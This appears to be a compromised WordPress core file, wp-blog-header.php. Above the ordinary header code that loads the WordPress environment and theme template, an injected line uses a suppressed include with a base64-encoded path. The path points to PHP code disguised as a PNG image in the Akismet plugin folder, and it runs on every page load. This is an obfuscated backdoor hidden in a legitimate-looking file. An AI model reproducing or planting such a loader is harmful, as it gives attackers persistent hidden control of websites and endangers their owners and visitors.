<?php @include
base64_decode("L2hvbWUvc2loam9oZGVtL2RtYy93d3cvYWxsZmFzaGlvbmJyYW5kcy93cC1jb250ZW50L3BsdWdpbnMvYWtpc21ldC9faW5jL2ltZy9sb2dvLXBvbnFxc3Fyby5wbmc=");?><?php
/**
* Loads the WordPress environment and template.
*
* @package WordPress
*/
if ( ! isset( $wp_did_header ) ) {
$wp_did_header = true;
// Load the WordPress library.
require_once __DIR__ . '/wp-load.php';
// Set up the WordPress query.
wp();
// Load the theme template.
require_once ABSPATH . WPINC . '/template-loader.php';
}